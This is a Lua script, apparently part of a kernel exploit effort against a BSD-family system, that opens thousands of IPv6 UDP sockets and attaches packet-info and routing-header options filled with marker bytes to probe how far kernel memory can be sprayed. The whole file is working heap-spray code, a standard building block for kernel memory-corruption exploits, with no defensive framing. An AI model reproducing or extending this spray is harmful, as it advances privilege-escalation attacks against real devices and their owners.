-- Find the real socket/option ceiling and WHY it caps. Three phases, each closes after.
syscall.resolve({ socket = 97, setsockopt = 105, close = 6, getpid = 20 })
local AF_INET6, SOCK_DGRAM = 0x1c, 2
local IPPROTO_IPV6, IPV6_PKTINFO, IPV6_RTHDR = 41, 46, 51
local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end

print("[SPRAY] pid=" .. num(syscall.getpid()))

-- phase A: plain AF_INET6 sockets only (no options)
local a = {}
for i = 1, 4000 do
  local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
  if s < 0 or s >= 0x10000 then print(string.format("[SPRAY] A plain-sock cap=%d errno_at_fail=%s", #a, errstr())); break end
  a[#a + 1] = s
end
print("[SPRAY] A opened " .. #a .. " plain sockets")
for _, s in ipairs(a) do syscall.close(s) end

-- phase B: socket + PKTINFO + RTHDR (the real container)
local pktinfo = memory.alloc(20); for i = 0, 19 do memory.write_byte(pktinfo + i, 0) end
for i = 0, 15 do memory.write_byte(pktinfo + i, 0xb2) end
local rthdr = memory.alloc(152)
for i = 0, 151 do memory.write_byte(rthdr + i, i >= 8 and 0xa1 or 0) end
memory.write_byte(rthdr + 1, 18); memory.write_byte(rthdr + 3, 9)
local b, bfull = {}, 0
for i = 1, 4000 do
  local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
  if s < 0 or s >= 0x10000 then print(string.format("[SPRAY] B sock cap=%d errno=%s", #b, errstr())); break end
  local p = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, 20))
  local r = num(syscall.setsockopt(s, IPPROTO_IPV6, IPV6_RTHDR, rthdr, 152))
  if p ~= 0 or r ~= 0 then
    if bfull == #b then print(string.format("[SPRAY] B setsockopt FAIL at #%d p=%d r=%d errno=%s", #b, p, r, errstr())) end
  else bfull = bfull + 1 end
  b[#b + 1] = s
end
print(string.format("[SPRAY] B opened %d sockets, %d full-option", #b, bfull))
for _, s in ipairs(b) do syscall.close(s) end
print("[SPRAY] done")
